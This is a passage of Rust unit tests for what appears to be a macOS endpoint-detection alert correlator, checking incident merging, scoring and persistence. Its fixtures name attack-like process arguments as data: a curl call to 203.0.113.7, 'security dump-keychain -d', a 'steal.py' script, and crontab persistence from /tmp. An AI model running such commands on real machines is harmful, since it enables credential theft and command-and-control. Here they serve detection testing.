        let p2 = f.add("722.2", Some("720.2"), "/usr/bin/python3", &["python3", "steal.py"], None);
        let c1 = f.spawn(&p1, 731, "/usr/bin/curl", &["curl", "http://203.0.113.7/c"]);
        let c2 = f.spawn(&p2, 732, "/usr/bin/security", &["security", "dump-keychain", "-d"]);
        let mut c = corr();
        let a = c.add_alert(alert(1, 0, &c1, Severity::Medium, "command_and_control", &[]), &f);
        let b = c.add_alert(alert(2, 1, &c2, Severity::High, "credential_access", &[]), &f);
        assert_ne!(a, b, "an unknown parent is never a join point on its own");

        f.add("720.1", Some(&zsh), "/bin/zsh", &[], None);
        let sh = f.add("720.2", Some(&zsh), "/bin/sh", &["sh", "/tmp/stage2.sh"], Some("720.1"));
        let cron = f.spawn(&sh, 733, "/usr/bin/crontab", &["crontab", "/tmp/c"]);
        let m = c.add_alert(alert(3, 2, &cron, Severity::Medium, "persistence", &["T1053.003"]), &f);
        assert_eq!(m, a.min(b));
        assert_eq!(c.incidents().count(), 1);
        let s = c.incident(m).unwrap().summary();
        assert_eq!(s.alerts, [1, 2, 3]);
        assert_eq!((s.root.as_str(), s.root_path.as_str()), ("720.2", "/bin/sh"));
        assert_eq!(s.tactics, ["persistence", "credential_access", "command_and_control"]);
        assert_eq!(c.gone, BTreeSet::from([a.max(b)]));
    }

    #[test]
    fn a_login_shell_whose_record_arrives_late_still_does_not_join() {
        let (mut f, _) = Fake::desktop();
        let p1 = f.add("901.2", Some("900.2"), "/usr/bin/python3", &["python3"], None);
        let p2 = f.add("902.2", Some("900.2"), "/usr/bin/ruby", &["ruby"], None);
        let mut c = corr();
        let a = c.add_alert(alert(1, 0, &p1, Severity::Low, "discovery", &[]), &f);
        let b = c.add_alert(alert(2, 1, &p2, Severity::Low, "discovery", &[]), &f);
        f.add("900.2", Some("500.1"), "/bin/zsh", &["-zsh"], None);
        let p3 = f.spawn("900.2", 903, "/usr/bin/curl", &["curl"]);
        let d = c.add_alert(alert(3, 2, &p3, Severity::Low, "command_and_control", &[]), &f);
        assert_eq!(BTreeSet::from([a, b, d]).len(), 3);
    }

    #[test]
    fn scoring_rewards_breadth_and_forward_progress() {
        assert_eq!(score(Severity::Low, 1, 1, 1), 10);
        assert_eq!(score(Severity::Critical, 1, 1, 1), 50);
        assert!(score(Severity::Medium, 3, 3, 3) > score(Severity::Medium, 3, 1, 3));
        assert_eq!(score(Severity::Critical, 14, 14, 50), 100);

        let m = |id: i64, min: i64, tactic: &str| Member {
            id,
            time: DateTime::from_timestamp(T0 + min * 60, 0).unwrap(),
            severity: Severity::Low,
            tactic: tactic.into(),
            techniques: vec![],
            top: None,
        };
        let forward = [m(1, 0, "execution"), m(2, 1, "persistence"), m(3, 2, "credential_access")];
        let backward = [m(1, 0, "credential_access"), m(2, 1, "persistence"), m(3, 2, "execution")];
        assert_eq!((progression(&forward), progression(&backward)), (3, 1));
    }

    #[test]
    fn real_process_table_gives_the_same_lineage() {
        use crate::store::testkit::{Script, proc};
        use nightjar_proto::Body;

        let mut st = crate::store::Store::memory().unwrap();
        let mut s = Script::new("mac-1");
        let term = proc(500, 1, "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal", Some((1, 1)));
        let zsh = s.spawn(&term, 600, "/bin/zsh", &["-zsh"]);
        let bash = s.spawn(&zsh, 610, "/bin/bash", &["bash", "-c", "x"]);
        let curl = s.spawn(&bash, 611, "/usr/bin/curl", &["curl"]);
        let sh = s.spawn(&bash, 612, "/bin/sh", &["sh", "/tmp/a.sh"]);
        let sec = s.spawn(&sh, 613, "/usr/bin/security", &["security", "dump-keychain", "-d"]);
        let other = s.spawn(&zsh, 620, "/usr/bin/curl", &["curl"]);
        s.push(&sec, Body::Exit { status: 0, signal: None });
        st.ingest(&s.batch("a")).unwrap();

        let mut c = corr();
        let a = c.add_alert(alert(1, 0, &curl.key.0, Severity::High, "command_and_control", &["T1105"]), &st);
        let b = c.add_alert(alert(2, 1, &sec.key.0, Severity::High, "credential_access", &[]), &st);
        let d = c.add_alert(alert(3, 2, &other.key.0, Severity::Medium, "command_and_control", &[]), &st);
        assert_eq!(a, b);
        assert_ne!(a, d);
        assert_eq!(c.incident(a).unwrap().root(), ("610.2".to_string(), "/bin/bash".to_string()));
    }

    fn db() -> Connection {
        let db = Connection::open_in_memory().unwrap();
        db.execute_batch(
            "PRAGMA foreign_keys = ON;
             CREATE TABLE alerts (id INTEGER PRIMARY KEY, host TEXT NOT NULL, rule TEXT NOT NULL, title TEXT NOT NULL,
                severity TEXT NOT NULL, tactic TEXT, technique TEXT, time TEXT NOT NULL, process TEXT NOT NULL,
                events TEXT NOT NULL, summary TEXT NOT NULL, status TEXT NOT NULL DEFAULT 'open');",
        )
        .unwrap();
        db.execute_batch(SCHEMA).unwrap();
        db
    }

    fn store_alert(db: &Connection, a: &AlertRef) {
        db.execute(
            "INSERT INTO alerts (id, host, rule, title, severity, tactic, technique, time, process, events, summary)
             VALUES (?1, ?2, 'r', 't', ?3, ?4, ?5, ?6, ?7, '[]', 's')",
            params![
                a.id,
                a.host,
                severity_text(a.severity),
                a.tactic,
                serde_json::to_string(&a.techniques).unwrap(),
                a.time.to_rfc3339(),
                a.process
            ],
        )
        .unwrap();
    }

    #[test]
    fn incidents_persist_merge_and_resume_after_restart() {
        let (mut f, zsh) = Fake::desktop();
        let db = db();
        let mut c = corr();
        let p1 = f.add("721.2", Some("720.2"), "/usr/bin/python3", &["python3"], None);
        let p2 = f.add("722.2", Some("720.2"), "/usr/bin/python3", &["python3"], None);
        for a in [
            alert(1, 0, &p1, Severity::Medium, "command_and_control", &[]),
            alert(2, 1, &p2, Severity::High, "credential_access", &[]),
        ] {
            store_alert(&db, &a);
            c.add_alert(a, &f);
        }
        c.save(&db).unwrap();
        assert_eq!(list(&db, Some("mac-1"), None, 10).unwrap().len(), 2);

        f.add("720.2", Some(&zsh), "/bin/sh", &["sh", "x.sh"], None);
        let cron = f.spawn("720.2", 733, "/usr/bin/crontab", &["crontab"]);
        let a3 = alert(3, 2, &cron, Severity::Medium, "persistence", &[]);
        store_alert(&db, &a3);
        let id = c.add_alert(a3, &f);
        c.save(&db).unwrap();
        let rows = list(&db, None, None, 10).unwrap();
        assert_eq!(rows.len(), 1);
        assert_eq!((rows[0].id, rows[0].alert_count, rows[0].severity.as_str()), (id, 3, "high"));
        let d = detail(&db, id).unwrap().unwrap();
        assert_eq!(d.alerts.iter().map(|a| a.id).collect::<Vec<_>>(), [1, 2, 3]);
        assert!(detail(&db, id + 1).unwrap().is_none());

        let now = DateTime::from_timestamp(T0 + 10 * 60, 0).unwrap();
        let mut r = Correlator::resume(&db, &f, now, Duration::minutes(30)).unwrap();
        assert_eq!(r.incident(id).unwrap().summary(), c.incident(id).unwrap().summary());
        let py = f.spawn("720.2", 734, "/usr/bin/python3", &["python3"]);
        let a4 = alert(4, 11, &py, Severity::Critical, "exfiltration", &[]);
        store_alert(&db, &a4);
        assert_eq!(r.add_alert(a4, &f), id);
        r.save(&db).unwrap();
        let row = &list(&db, None, None, 10).unwrap()[0];
        assert_eq!((row.alert_count, row.severity.as_str()), (4, "critical"));
        let fresh = Correlator::resume(&db, &f, now + Duration::hours(3), Duration::minutes(30)).unwrap();
        assert_eq!(fresh.incidents().count(), 0);
        assert_eq!(fresh.next_id, id + 2);
    }
}
